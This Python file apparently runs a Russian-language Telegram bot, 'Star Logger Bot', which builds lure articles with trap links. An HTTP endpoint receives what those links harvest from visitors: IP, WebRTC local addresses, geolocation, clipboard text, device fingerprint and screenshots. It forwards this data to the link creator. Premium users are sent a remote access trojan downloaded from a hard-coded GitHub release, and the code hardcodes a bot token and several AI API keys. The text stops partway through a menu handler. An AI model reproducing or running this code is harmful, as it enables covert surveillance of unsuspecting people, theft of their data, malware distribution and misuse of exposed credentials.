# language: Python, file: main.py, target: Star Logger Bot, Python 3.11+
import time
import string
import secrets
import sqlite3
import logging
import urllib.parse
import threading
import tempfile
import html
import json
import base64
import io
import os
import socket
import re
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse

import requests

import telebot
from telebot import types
from telebot.apihelper import ApiTelegramException
from telegraph import Telegraph

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[logging.StreamHandler(), logging.FileHandler("bot.log", encoding="utf-8")],
)

# ---------- CONFIG ----------
BOT_TOKEN = "9185815662:AAGXQ6dj9rzieFKvuR63_uJepOe2_Nhegy4"
BOT_USERNAME = "LoggStar_Rubot"
ADMIN_IDS = [8297446667]
LOG_CHAT_ID = -1004382024668
WORKER_URL = "https://trak.geminialex12.workers.dev"
FADEHOST_URL = "https://laplace.fadehost.com"

CHANNEL_ID = -1004336153105
CHANNEL_LINK = "https://t.me/+c3xyHely39ozNDYy"
SUPPORT = "@boyfrer"
BOT_LINK = f"https://t.me/{BOT_USERNAME}?start="
RAT_URL = "https://github.com/geminialex12-hue/Ekskks/releases/download/V1.0/SystemUpdate.7z"

# ---------- HIT SERVER ----------
# ключ: фри-хосты обычно экспонируют $PORT. бот ДОЛЖЕН слушать именно его.
# если платформа задаёт PORT — берём его. иначе падаем на HIT_PORT=8080.
HIT_PORT = int(os.environ.get("PORT") or os.environ.get("HIT_PORT") or "8080")
HIT_BIND = "0.0.0.0"

HIT_SECRET = "c4f2e8a91b7d3f6e5a0c8b2d9e1f4a7c"
HIT_MAX_BODY = 2 * 1024 * 1024
SCREEN_MAX_BYTES = 800 * 1024
RATE_LIMIT_PER_MIN = 120

REF_REWARD = 0.15

# ---------- PERSISTENT DB ----------
# /data/ — типичный персистентный volume у фри-хостов. проверяем на месте.
def _resolve_db_path():
    env = os.environ.get("DB_PATH")
    if env:
        return env
    for cand in ("/data/database2.db", "/app/data/database2.db"):
        parent = os.path.dirname(cand)
        if os.path.isdir(parent) and os.access(parent, os.W_OK):
            return cand
    return "database2.db"

DB_PATH = _resolve_db_path()

TELEGRAPH_TOKEN = ""   # опционально; можно ставить через /set_token (пишется в settings)

# ---------- AI KEYS (склейка "+") ----------
GOOGLE_KEY = "AQ." + "Ab8RN6I_fsxT5cBStq" + "UFjDc_wfaMI_IW5Hanc" + "IAXni8PtUgiYA"
GROQ_KEY = "gsk_" + "puMc23GoRu8Kgqva" + "g7BqWGdyb3FYSL63zp" + "SYmcxSSwSKQHRj5qm0"
OPENROUTER_KEY = (
    "sk-" + "or-v1-65351102" + "d6baf880d50877" + "1bf7081c13709361"
    + "b0dda4135f9ccd39" + "2c77cc521e"
)

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", num_threads=32)
_telegraph_obj = None
_telegraph_lock = threading.Lock()

_active_ai_users = {}
_sub_cache = {}
_recent_hits = {}
_recent_lock = threading.Lock()
_rate_bucket = {}
_rate_lock = threading.Lock()

# ---------- DB ----------
def _conn():
    c = sqlite3.connect(DB_PATH, timeout=15, check_same_thread=False)
    c.row_factory = sqlite3.Row
    return c

def db_init():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True) if os.path.dirname(DB_PATH) else None
    with _conn() as c:
        c.execute("PRAGMA journal_mode=WAL;")
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users (
            id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER UNIQUE, username TEXT,
            is_premium INTEGER DEFAULT 0, premium_until INTEGER DEFAULT 0, reminded INTEGER DEFAULT 0,
            created_at TEXT, banned INTEGER DEFAULT 0, frozen INTEGER DEFAULT 0,
            phone TEXT DEFAULT '—', ip TEXT DEFAULT '—', referrer_id INTEGER DEFAULT 0,
            ref_balance REAL DEFAULT 0, ref_rewarded INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS balance (user_id INTEGER PRIMARY KEY, amount REAL DEFAULT 0);
        CREATE TABLE IF NOT EXISTS links (
            slug TEXT PRIMARY KEY, title TEXT, created_by INTEGER,
            created_at INTEGER, hits INTEGER DEFAULT 0,
            body TEXT DEFAULT '', img_url TEXT DEFAULT ''
        );
        CREATE TABLE IF NOT EXISTS settings (key TEXT PRIMARY KEY, value TEXT);
        CREATE TABLE IF NOT EXISTS pending (
            user_id INTEGER PRIMARY KEY, kind TEXT NOT NULL, payload TEXT, updated_at INTEGER
        );
        """)
        for col in ("reminded",):
            cols = [r["name"] for r in c.execute("PRAGMA table_info(users)").fetchall()]
            if col not in cols:
                c.execute(f"ALTER TABLE users ADD COLUMN {col} INTEGER DEFAULT 0")
        lcols = [r["name"] for r in c.execute("PRAGMA table_info(links)").fetchall()]
        if "body" not in lcols:
            c.execute("ALTER TABLE links ADD COLUMN body TEXT DEFAULT ''")
        if "img_url" not in lcols:
            c.execute("ALTER TABLE links ADD COLUMN img_url TEXT DEFAULT ''")

# ---------- SETTINGS ----------
def get_setting(key, default=None):
    with _conn() as c:
        r = c.execute("SELECT value FROM settings WHERE key=?", (key,)).fetchone()
        return r["value"] if r else default

def set_setting(key, value):
    with _conn() as c:
        c.execute(
            "INSERT INTO settings (key, value) VALUES (?,?) "
            "ON CONFLICT(key) DO UPDATE SET value=excluded.value",
            (key, str(value)),
        )

# ---------- USERS ----------
def get_user_info(user_id):
    with _conn() as c:
        return c.execute("SELECT * FROM users WHERE user_id=?", (user_id,)).fetchone()

def register(user_id, username, ref_id=0):
    with _conn() as c:
        cur = c.execute(
            "INSERT OR IGNORE INTO users (user_id, username, created_at, referrer_id) "
            "VALUES (?,?,?,?)",
            (user_id, username or "", datetime.now().isoformat(), int(ref_id)),
        )
        if cur.rowcount == 0:
            c.execute("UPDATE users SET username=? WHERE user_id=?", (username or "", user_id))
            return
        c.execute("INSERT OR IGNORE INTO balance (user_id, amount) VALUES (?, 0)", (user_id,))
        if ref_id and int(ref_id) != user_id:
            ref = c.execute(
                "SELECT user_id FROM users WHERE user_id=?", (int(ref_id),)
            ).fetchone()
            if ref:
                c.execute("UPDATE balance SET amount = amount + ? WHERE user_id=?",
                          (REF_REWARD, int(ref_id)))
                c.execute("UPDATE users SET ref_balance = ref_balance + ? WHERE user_id=?",
                          (REF_REWARD, int(ref_id)))

def is_premium(user_id):
    if user_id in ADMIN_IDS:
        return True
    with _conn() as c:
        r = c.execute("SELECT premium_until FROM users WHERE user_id=?", (user_id,)).fetchone()
        return bool(r and r["premium_until"] > int(time.time()))

def get_balance(user_id):
    with _conn() as c:
        r = c.execute("SELECT amount FROM balance WHERE user_id=?", (user_id,)).fetchone()
        return float(r["amount"]) if r else 0.0

def add_balance(user_id, amount):
    with _conn() as c:
        c.execute(
            "INSERT INTO balance (user_id, amount) VALUES (?,?) "
            "ON CONFLICT(user_id) DO UPDATE SET amount = amount + ?",
            (user_id, amount, amount),
        )
    return get_balance(user_id)

def give_premium(user_id, days):
    with _conn() as c:
        r = c.execute("SELECT premium_until FROM users WHERE user_id=?", (user_id,)).fetchone()
        base = max(int(time.time()), r["premium_until"] if r else 0)
        c.execute(
            "UPDATE users SET is_premium=1, premium_until=?, reminded=0 WHERE user_id=?",
            (base + days * 86400, user_id),
        )

def buy_premium(user_id, days, price):
    with _conn() as c:
        row = c.execute("SELECT amount FROM balance WHERE user_id=?", (user_id,)).fetchone()
        if not row or row["amount"] < price:
            return False
        c.execute("UPDATE balance SET amount = amount - ? WHERE user_id=?", (price, user_id))
        r = c.execute("SELECT premium_until FROM users WHERE user_id=?", (user_id,)).fetchone()
        base = max(int(time.time()), r["premium_until"] if r else 0)
        c.execute(
            "UPDATE users SET is_premium=1, premium_until=?, reminded=0 WHERE user_id=?",
            (base + days * 86400, user_id),
        )
    return True

def get_all_users(limit=10, offset=0):
    with _conn() as c:
        return c.execute(
            "SELECT u.user_id, u.username, u.is_premium, u.banned, u.frozen, u.phone, u.ip, "
            "COALESCE(b.amount, 0) as balance FROM users u "
            "LEFT JOIN balance b ON u.user_id = b.user_id "
            "ORDER BY u.created_at DESC LIMIT ? OFFSET ?",
            (limit, offset),
        ).fetchall()

def get_total_users_count():
    with _conn() as c:
        return c.execute("SELECT COUNT(*) FROM users").fetchone()[0]

def user_counts():
    with _conn() as c:
        total = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
        premium = c.execute(
            "SELECT COUNT(*) FROM users WHERE premium_until > ?", (int(time.time()),)
        ).fetchone()[0]
        return total, premium

# ---------- PENDING ----------
def set_pending(user_id, kind, payload):
    with _conn() as c:
        c.execute(
            """INSERT INTO pending (user_id, kind, payload, updated_at) VALUES (?,?,?,?)
               ON CONFLICT(user_id) DO UPDATE SET kind=excluded.kind,
               payload=excluded.payload, updated_at=excluded.updated_at""",
            (user_id, kind, json.dumps(payload, ensure_ascii=False), int(time.time())),
        )

def pop_pending(user_id):
    with _conn() as c:
        row = c.execute("SELECT kind, payload FROM pending WHERE user_id=?", (user_id,)).fetchone()
        if row:
            c.execute("DELETE FROM pending WHERE user_id=?", (user_id,))
            try:
                return row["kind"], json.loads(row["payload"])
            except Exception:
                return row["kind"], {}
    return None, None

def get_pending_kind(user_id):
    with _conn() as c:
        row = c.execute("SELECT kind FROM pending WHERE user_id=?", (user_id,)).fetchone()
        return row["kind"] if row else None

# ---------- LINKS ----------
def create_link(slug, title, created_by, body="", img_url=""):
    with _conn() as c:
        c.execute(
            "INSERT INTO links (slug, title, created_by, created_at, body, img_url) "
            "VALUES (?,?,?,?,?,?)",
            (slug, title, created_by, int(time.time()), body or "", img_url or ""),
        )

def get_user_links_count(user_id):
    with _conn() as c:
        return c.execute("SELECT COUNT(*) FROM links WHERE created_by=?", (user_id,)).fetchone()[0]

def get_user_links(user_id, limit=20):
    with _conn() as c:
        return c.execute(
            "SELECT slug, title, hits, created_at FROM links WHERE created_by=? "
            "ORDER BY created_at DESC LIMIT ?",
            (user_id, limit),
        ).fetchall()

# ---------- UTILS ----------
def check_sub(user_id):
    if user_id in ADMIN_IDS:
        return True
    now = time.time()
    cached = _sub_cache.get(user_id)
    if cached and now - cached[0] < 60:
        return cached[1]
    try:
        status = bot.get_chat_member(CHANNEL_ID, user_id).status
        ok = status in ("member", "administrator", "creator")
    except Exception:
        ok = False
    _sub_cache[user_id] = (now, ok)
    return ok

def send_log(text):
    if not LOG_CHAT_ID:
        return
    try:
        bot.send_message(LOG_CHAT_ID, text, disable_web_page_preview=True)
    except Exception:
        pass

def slug_gen(n=8):
    return "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(n))

def make_trap_link(title, created_by, is_prem, username="", body="", img_url=""):
    for _ in range(6):
        slug = slug_gen(10 if is_prem else 8)
        with _conn() as c:
            if not c.execute("SELECT 1 FROM links WHERE slug=?", (slug,)).fetchone():
                break
    else:
        raise RuntimeError("slug space exhausted")
    create_link(slug, title, created_by, body, img_url)
    q_title = urllib.parse.quote(title or "—")
    q_user = urllib.parse.quote(username or "—")
    return f"{WORKER_URL}/t/{slug}?t={q_title}&u={q_user}&cid={created_by}", slug

# ---------- TELEGRAPH (не падает, если недоступен) ----------
def _get_telegraph():
    global _telegraph_obj
    with _telegraph_lock:
        if _telegraph_obj is not None:
            return _telegraph_obj
        tok = get_setting("telegraph_token", "") or TELEGRAPH_TOKEN
        if tok:
            try:
                _telegraph_obj = Telegraph(access_token=tok)
                logging.info("telegraph: stored token")
                return _telegraph_obj
            except Exception as e:
                logging.warning(f"telegraph stored token failed: {e}")
        try:
            _telegraph_obj = Telegraph()
            logging.info("telegraph: anonymous")
            return _telegraph_obj
        except Exception as e:
            logging.warning(f"telegraph anon failed: {e}")
            return None

def _telegraph_create_page(title, html_content, retries=2):
    last_err = None
    for attempt in range(retries):
        obj = _get_telegraph()
        if obj is None:
            last_err = Exception("client unavailable")
            time.sleep(0.5)
            continue
        try:
            return obj.create_page(
                title=title,
                html_content=html_content,
                author_name="Star Logger",
                author_url=f"https://t.me/{BOT_USERNAME}",
            )
        except Exception as e:
            last_err = e
            logging.warning(f"telegraph attempt {attempt+1}: {e}")
            global _telegraph_obj
            _telegraph_obj = None
            time.sleep(0.8)
    raise last_err if last_err else Exception("telegraph failed")

def make_article(title, text, img_url, author_id):
    u = get_user_info(author_id)
    username = (u["username"] if u else "") or ""
    trap_url, slug = make_trap_link(
        title, author_id, is_premium(author_id), username,
        body=(text or ""), img_url=(img_url or ""),
    )
    safe_text = html.escape(text or "").replace("\n", "<br>")
    safe_url = html.escape(trap_url, quote=True)
    html_content = f"<p>{safe_text}</p><p><a href='{safe_url}'>Продолжение тут</a></p>"
    if img_url and img_url.startswith("http"):
        html_content += f"<img src='{html.escape(img_url, quote=True)}'>"

    local_article_url = f"{FADEHOST_URL}/a/{slug}"
    try:
        page = _telegraph_create_page((title or "—")[:120], html_content)
        url = f"https://telegra.ph/{page['path']}"
        return (
            f"<b>⭐️ Статья создана</b>\n\n"
            f"Тема: {html.escape(title or '—')}\n"
            f"Telegraph: {url}\n"
            f"Копия: <code>{local_article_url}</code>\n"
            f"Ловушка: <code>{trap_url}</code>"
        ), url
    except Exception as e:
        logging.info(f"telegraph skip slug={slug}: {e}")
        return (
            f"<b>⭐️ Статья создана</b>\n\n"
            f"Тема: {html.escape(title or '—')}\n"
            f"Статья: <code>{local_article_url}</code>\n"
            f"Ловушка: <code>{trap_url}</code>\n\n"
            f"<i>Telegraph недоступен с этого IP. Статья отдаётся с fadehost "
            f"напрямую. Ловушка работает независимо.</i>"
        ), local_article_url

# ---------- RAT ----------
def send_rat_file(chat_id):
    file_id = get_setting("rat_file_id")
    caption = "🦠 <b>Ваш RAT-клиент</b>\n\n🔐 Пароль: <code>123</code>"
    if file_id:
        try:
            bot.send_document(chat_id, file_id, caption=caption)
            return
        except Exception as e:
            logging.info("rat file_id stale: %s", e)
            set_setting("rat_file_id", "")
    msg = bot.send_message(chat_id, "⏳ <i>Скачиваю архив…</i>")
    threading.Thread(
        target=_download_rat, args=(chat_id, msg.message_id, caption), daemon=True
    ).start()

def _download_rat(chat_id, msg_id, caption):
    tmp_path = None
    try:
        r = requests.get(RAT_URL, stream=True, timeout=120, allow_redirects=True)
        r.raise_for_status()
        total = int(r.headers.get("Content-Length", 0))
        with tempfile.NamedTemporaryFile(delete=False, suffix=".7z") as tmp:
            tmp_path = tmp.name
            done, last = 0, 0.0
            for chunk in r.iter_content(chunk_size=64 * 1024):
                if not chunk:
                    continue
                tmp.write(chunk)
                done += len(chunk)
                now = time.time()
                if total and now - last > 1.2:
                    pct = int(done * 100 / total)
                    try:
                        bot.edit_message_text(
                            f"⏳ {pct}% ({done//1024}/{total//1024} КБ)",
                            chat_id, msg_id)
                    except ApiTelegramException:
                        pass
                    last = now
        with open(tmp_path, "rb") as f:
            sent = bot.send_document(chat_id, f, caption=caption)
        if sent and sent.document:
            set_setting("rat_file_id", sent.document.file_id)
        try:
            bot.delete_message(chat_id, msg_id)
        except Exception:
            pass
    except Exception as e:
        try:
            bot.edit_message_text(f"❌ {e}", chat_id, msg_id)
        except Exception:
            pass
    finally:
        if tmp_path and os.path.exists(tmp_path):
            try:
                os.remove(tmp_path)
            except Exception:
                pass

# ---------- HIT SERVER ----------
def _should_notify(slug, ip, cooldown=60):
    key, now = (slug, ip), time.time()
    with _recent_lock:
        if now - _recent_hits.get(key, 0) < cooldown:
            return False
        _recent_hits[key] = now
        if len(_recent_hits) > 5000:
            cutoff = now - cooldown * 2
            for k in [k for k, v in _recent_hits.items() if v < cutoff]:
                _recent_hits.pop(k, None)
    return True

def _rate_ok(ip):
    now = time.time()
    with _rate_lock:
        cnt, start = _rate_bucket.get(ip, (0, now))
        if now - start >= 60:
            _rate_bucket[ip] = (1, now)
            return True
        if cnt >= RATE_LIMIT_PER_MIN:
            return False
        _rate_bucket[ip] = (cnt + 1, start)
        return True

class _HitHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        path = urlparse(self.path).path
        client_ip = (
            self.headers.get("X-Forwarded-For", self.client_address[0]).split(",")[0].strip()
        )
        logging.info(f"POST path={path} from={client_ip} "
                     f"n={self.headers.get('Content-Length', '?')}")

        if path != "/webhook_hit":
            logging.warning(f"hit 404 path={path}")
            return self._reply(404, {"err": "not found"})

        got = self.headers.get("X-Secret", "")
        if HIT_SECRET and got != HIT_SECRET:
            logging.warning(f"hit 403 secret got={got[:8]}…")
            return self._reply(403, {"err": "forbidden"})

        if not _rate_ok(client_ip):
            logging.warning(f"hit 429 ip={client_ip}")
            return self._reply(429, {"err": "rate limited"})

        try:
            n = int(self.headers.get("Content-Length", "0"))
            if n <= 0 or n > HIT_MAX_BODY:
                logging.warning(f"hit 413 n={n}")
                return self._reply(413, {"err": "too large"})
            data = json.loads(self.rfile.read(n))
        except Exception as e:
            logging.warning(f"hit 400 bad json: {e}")
            return self._reply(400, {"err": "bad json"})

        try:
            ctx = _accept_hit(data)
        except Exception as e:
            logging.exception(f"hit accept failed: {e}")
            return self._reply(500, {"err": "internal"})

        if ctx is not None:
            threading.Thread(target=_deliver_hit, args=(ctx,), daemon=True).start()

        self._reply(200, {"ok": True})

    def do_GET(self):
        path = urlparse(self.path).path
        if path in ("/", "/healthz"):
            return self._reply(200, {
                "ok": True, "port": HIT_PORT, "pid": os.getpid(),
                "db": DB_PATH, "host": socket.gethostname(),
            })
        m = re.match(r"^/a/([A-Za-z0-9]{6,12})$", path)
        if m:
            return self._serve_article(m.group(1))
        return self._reply(404, {"err": "not found"})

    def _serve_article(self, slug):
        with _conn() as c:
            row = c.execute(
                "SELECT title, body, img_url FROM links WHERE slug=?", (slug,)
            ).fetchone()
        if not row:
            return self._reply_html(404, "<h1>404</h1><p>Статья не найдена.</p>")
        title = html.escape(row["title"] or "—")
        body_html = html.escape(row["body"] or "").replace("\n", "<br>")
        img_html = ""
        if row["img_url"] and row["img_url"].startswith("http"):
            img_html = (f"<img src='{html.escape(row['img_url'])}' "
                        f"style='max-width:100%;border-radius:8px;margin:16px 0'>")
        trap = f"{WORKER_URL}/t/{slug}"
        doc = f"""<!doctype html>
<html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="referrer" content="no-referrer">
<title>{title}</title>
<style>body{{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;
max-width:640px;margin:40px auto;padding:0 20px;line-height:1.65;color:#1a1a1a}}
h1{{font-size:26px}}.cont{{display:inline-block;margin-top:24px;padding:10px 20px;
background:#2481cc;color:#fff;text-decoration:none;border-radius:6px;font-weight:600}}</style>
</head><body><h1>{title}</h1>{img_html}<p>{body_html}</p>
<a class="cont" href="{html.escape(trap, quote=True)}">Читать полностью →</a>
</body></html>"""
        self._reply_html(200, doc)

    def _reply_html(self, code, s):
        body = s.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def _reply(self, code, obj):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass

def _accept_hit(data):
    if not isinstance(data, dict):
        return None
    slug = (data.get("slug") or "").strip()
    if not slug:
        logging.info("accept_hit: empty slug")
        return None
    with _conn() as c:
        c.execute("UPDATE links SET hits = hits + 1 WHERE slug=?", (slug,))
        row = c.execute(
            "SELECT created_by, title, hits FROM links WHERE slug=?", (slug,)
        ).fetchone()
    if not row:
        logging.warning(f"accept_hit: slug={slug} NOT in links")
        return None
    logging.info(f"accept_hit: slug={slug} owner={row['created_by']} hits={row['hits']}")
    return {
        "owner": row["created_by"], "hits": row["hits"],
        "link_title": row["title"] or "—", "slug": slug,
        "ip": str(data.get("ip") or "—")[:64],
        "country": str(data.get("country") or "—")[:8],
        "title": str(data.get("title") or "—")[:120],
        "user": str(data.get("user") or "—")[:64],
        "fp": data.get("fp") if isinstance(data.get("fp"), dict) else {},
    }

def _deliver_hit(ctx):
    owner = ctx["owner"]; hits = ctx["hits"]; slug = ctx["slug"]
    ip = ctx["ip"]; country = ctx["country"]; fp = ctx["fp"]
    page_title = html.escape(ctx["title"]); page_user = html.escape(ctx["user"])
    link_title = html.escape(ctx["link_title"])

    def g(k, cap=64):
        return html.escape(str(fp.get(k) if fp.get(k) is not None else "—")[:cap])

    local_ips = g("local_ips", 120); clipboard = g("clipboard", 400)
    geo_line = "—"
    lat, lon = fp.get("geo_lat"), fp.get("geo_lon")
    if lat is not None and lon is not None:
        try:
            geo_line = (f"<a href='https://maps.google.com/?q={lat},{lon}'>"
                        f"{float(lat):.5f}, {float(lon):.5f}</a> "
                        f"(±{fp.get('geo_acc') or '?'} м)")
        except Exception:
            geo_line = "—"

    card = (
        f"🎣 <b>Hit #{hits}</b> — {link_title}\n<code>{slug}</code>\n\n"
        f"<b>🌐 Сеть</b>\nIP: <code>{html.escape(ip)}</code> ({html.escape(country)})\n"
        f"WebRTC local: <code>{local_ips}</code>\n"
        f"TZ: {g('timezone')} · Lang: {g('lang', 16)}\n\n"
        f"<b>🖥 Устройство</b>\nScreen: {g('screen', 32)} · Win: {g('window', 32)} · DPR: {g('dpr', 8)}\n"
        f"Platform: <code>{g('platform', 48)}</code>\n"
        f"Cores: {g('cores', 8)} · RAM: {g('memory', 8)} · Touch: {g('touch', 8)}\n"
        f"UA: <code>{g('ua', 180)}</code>\n\n"
        f"<b>📍 Гео</b>\n{geo_line}\n\n"
        f"<b>📋 Клипборд</b>\n<code>{clipboard or '—'}</code>\n\n"
        f"<b>📄 Страница</b>\nTitle: {page_title}\nUser: {page_user}"
    )

    if not _should_notify(slug, ip):
        logging.info(f"deliver: dedup slug={slug} ip={ip}")
        return

    try:
        bot.send_message(owner, card, disable_web_page_preview=True)
        logging.info(f"deliver: card→{owner} slug={slug}")
    except Exception as e:
        logging.warning(f"deliver card fail {owner}: {e}")

    shot = fp.get("screenshot")
    if isinstance(shot, str) and shot.startswith("data:image/"):
        try:
            _, b64 = shot.split(",", 1)
            raw = base64.b64decode(b64)
            if len(raw) <= SCREEN_MAX_BYTES:
                bio = io.BytesIO(raw); bio.name = f"screen_{slug}_{hits}.jpg"
                bot.send_photo(owner, bio, caption=f"📸 Скриншот — hit #{hits}")
            else:
                bot.send_message(owner, f"📸 Скриншот {len(raw)//1024} КБ — пропущен",
                                 disable_web_page_preview=True)
        except Exception as e:
            logging.warning(f"screen fail: {e}")

    try:
        slim = {k: v for k, v in fp.items() if k != "screenshot"}
        bio = io.BytesIO(json.dumps(slim, ensure_ascii=False, indent=2).encode("utf-8"))
        bio.name = f"fp_{slug}_{hits}.json"
        bot.send_document(owner, bio, caption=f"📄 FP JSON — hit #{hits}")
    except Exception as e:
        logging.warning(f"json fail: {e}")

def _start_hit_server():
    logging.info(f"binding {HIT_BIND}:{HIT_PORT} (env PORT={os.environ.get('PORT')})")
    try:
        srv = ThreadingHTTPServer((HIT_BIND, HIT_PORT), _HitHandler)
        logging.info(f"hit server listening on {HIT_BIND}:{HIT_PORT}")
        srv.serve_forever()
    except OSError as e:
        logging.error(f"HIT SERVER BIND FAILED port={HIT_PORT}: {e}")
        logging.error("платформа не даёт этот порт. проверь $PORT env.")

# ---------- REMINDER ----------
def reminder_worker():
    while True:
        try:
            now = int(time.time()); target = now + 24 * 3600
            with _conn() as c:
                users = c.execute(
                    "SELECT user_id FROM users WHERE premium_until BETWEEN ? AND ? AND reminded=0",
                    (now, target),
                ).fetchall()
                for u in users:
                    try:
                        bot.send_message(
                            u["user_id"],
                            "⚠️ <b>Подписка истекает через 24 часа.</b>",
                            reply_markup=types.InlineKeyboardMarkup().add(
                                types.InlineKeyboardButton("💎 Продлить",
                                    callback_data="buy_premium_menu")))
                        c.execute("UPDATE users SET reminded=1 WHERE user_id=?",
                                  (u["user_id"],))
                    except Exception:
                        pass
            time.sleep(3600)
        except Exception:
            time.sleep(60)

# ---------- MENUS ----------
def safe_edit(call, text, kb=None):
    try:
        if call.message.photo:
            bot.edit_message_caption(chat_id=call.message.chat.id,
                message_id=call.message.message_id, caption=text, reply_markup=kb)
        else:
            bot.edit_message_text(text, chat_id=call.message.chat.id,
                message_id=call.message.message_id, reply_markup=kb)
    except ApiTelegramException as e:
        if "message is not modified" not in str(e):
            bot.send_message(call.message.chat.id, text, reply_markup=kb)

def send_banner(chat_id, text, kb):
    if os.path.exists("had2.jpg"):
        try:
            with open("had2.jpg", "rb") as f:
                bot.send_photo(chat_id, f, caption=text, reply_markup=kb); return
        except Exception:
            pass
    bot.send_message(chat_id, text, reply_markup=kb)

def show_main_menu(uid):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(types.InlineKeyboardButton("🌟 Создать логгер", callback_data="logger"))
    kb.add(types.InlineKeyboardButton("🤖 Чат с ИИ", callback_data="ai_menu"))
    kb.add(types.InlineKeyboardButton("📙 Мануалы", url="https://t.me/c/2133502681/33"))
    kb.add(types.InlineKeyboardButton("👤 Профиль", callback_data="cabinet"))
    kb.add(types.InlineKeyboardButton("⭐️ Канал", url=CHANNEL_LINK))
    prem = " 💎" if is_premium(uid) else ""
    text = (f"<b>⭐️Star Logger Bot!{prem}</b>\n"
            f"=============================\n<b>Главное меню</b>\n"
            f"💰 Баланс: {get_balance(uid):.2f}$\n🆔 ID: <code>{uid}</code>")
    send_banner(uid, text, kb)

# ---------- START ----------
@bot.message_handler(commands=["start"])
def cmd_start(message):
    uid = message.from_user.id
    _active_ai_users.pop(uid, None); pop_pending(uid)
    ref_id = 0
    parts = message.text.split()
    if len(parts) > 1 and parts[1].startswith("ref_"):
        try: ref_id = int(parts[1].split("_", 1)[1])
        except Exception: ref_id = 0
    try: register(uid, message.from_user.username or "", ref_id)
    except Exception as e: logging.warning(f"register failed {uid}: {e}")
    if not check_sub(uid) and uid not in ADMIN_IDS:
        kb = types.InlineKeyboardMarkup().add(
            types.InlineKeyboardButton("📢 Подписаться", url=CHANNEL_LINK),
            types.InlineKeyboardButton("✅ Проверить", callback_data="check_sub"))
        return bot.send_message(uid, "<b>⚠️ Подпишись на канал!</b>", reply_markup=kb)
    show_main_menu(uid)

@bot.callback_query_handler(func=lambda c: c.data == "check_sub")
def cb_check_sub(call):
    if check_sub(call.from_user.id):
        try: bot.delete_message(call.message.chat.id, call.message.message_id)
        except Exception: pass
        show_main_menu(call.message.chat.id)

@bot.callback_query_handler(func=lambda c: c.data == "home")
def cb_home(call):
    _active_ai_users.pop(call.from_user.id, None); pop_pending(call.from_user.id)
    try: bot.delete_message(call.message.chat.id, call.message.message_id)
    except Exception: pass
    show_main_menu(call.message.chat.id)

@bot.callback_query_handler(func=lambda c: c.data == "cabinet")
def cb_cabinet(call):
    uid = call.message.chat.id
    prem = "💎 Premium" if is_premium(uid) else "Обычный"
    text = (f"<b>👤 Профиль</b>\nID: <code>{uid}</code>\nСтатус: {prem}\n"
            f"Баланс: {get_balance(uid):.2f}$\nРеф. ссылка: <code>{BOT_LINK}ref_{uid}</code>")
    kb = types.InlineKeyboardMarkup(row_width=1)
    if not is_premium(uid):
        kb.add(types.InlineKeyboardButton("💎 Купить Premium", callback_data="buy_premium_menu"))
    if is_premium(uid):
        kb.add(types.InlineKeyboardButton("📊 Мои ссылки", callback_data="my_links"))
        kb.add(types.InlineKeyboardButton("🦠 Скачать RAT", callback_data="get_rat_exe"))
    kb.add(types.InlineKeyboardButton("❌ Назад", callback_data="home"))
    safe_edit(call, text, kb)

@bot.callback_query_handler(func=lambda c: c.data == "my_links")
def cb_my_links(call):
    uid = call.from_user.id
    rows = get_user_links(uid)
    if not rows:
        kb = types.InlineKeyboardMarkup().add(
            types.InlineKeyboardButton("⬅️ Назад", callback_data="cabinet"))
        return safe_edit(call, "<b>📊 Мои ссылки</b>\n\n<i>Пока пусто.</i>", kb)
    kb = types.InlineKeyboardMarkup(row_width=1); total = 0
    for r in rows:
        total += r["hits"]
        kb.add(types.InlineKeyboardButton(
            f"👁 {r['hits']:>3} · {(r['title'] or '—')[:28]} · {r['slug'][:6]}…",
            callback_data=f"link_det_{r['slug']}"))
    kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="cabinet"))
    safe_edit(call, f"<b>📊 Мои ссылки</b>\nВсего хитов: <b>{total}</b>", kb)

@bot.callback_query_handler(func=lambda c: c.data.startswith("link_det_"))
def cb_link_detail(call):
    slug = call.data[len("link_det_"):]
    with _conn() as c:
        r = c.execute("SELECT * FROM links WHERE slug=? AND created_by=?",
                      (slug, call.from_user.id)).fetchone()
    if not r:
        return bot.answer_callback_query(call.id, "❌ Не найдена", show_alert=True)
    url = f"{WORKER_URL}/t/{slug}"
    txt = (f"<b>🔗 {html.escape(r['title'] or '—')}</b>\n"
           f"Slug: <code>{slug}</code>\nХитов: <b>{r['hits']}</b>\n"
           f"Создана: {datetime.fromtimestamp(r['created_at']).strftime('%d.%m.%Y %H:%M')}\n\n"
           f"<code>{url}</code>")
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        types.InlineKeyboardButton("📤 Поделиться",
            url=f"https://t.me/share/url?url={urllib.parse.quote(url)}"),
        types.InlineKeyboardButton("⬅️ К ссылкам", callback_data="my_links"))
    safe_edit(call, txt, kb)

@bot.callback_query_handler(func=lambda c: c.data == "get_rat_exe")
def cb_get_rat(call):
    if not is_premium(call.from_user.id):
        return bot.answer_callback_query(call.id, "❌ Только Premium!", show_alert=True)
    bot.answer_callback_query(call.id)
    send_rat_file(call.from_user.id)

@bot.callback_query_handler(func=lambda c: c.data == "buy_premium_menu")
def cb_buy_premium_menu(call):
    kb = types.InlineKeyboardMarkup(row_width=1)
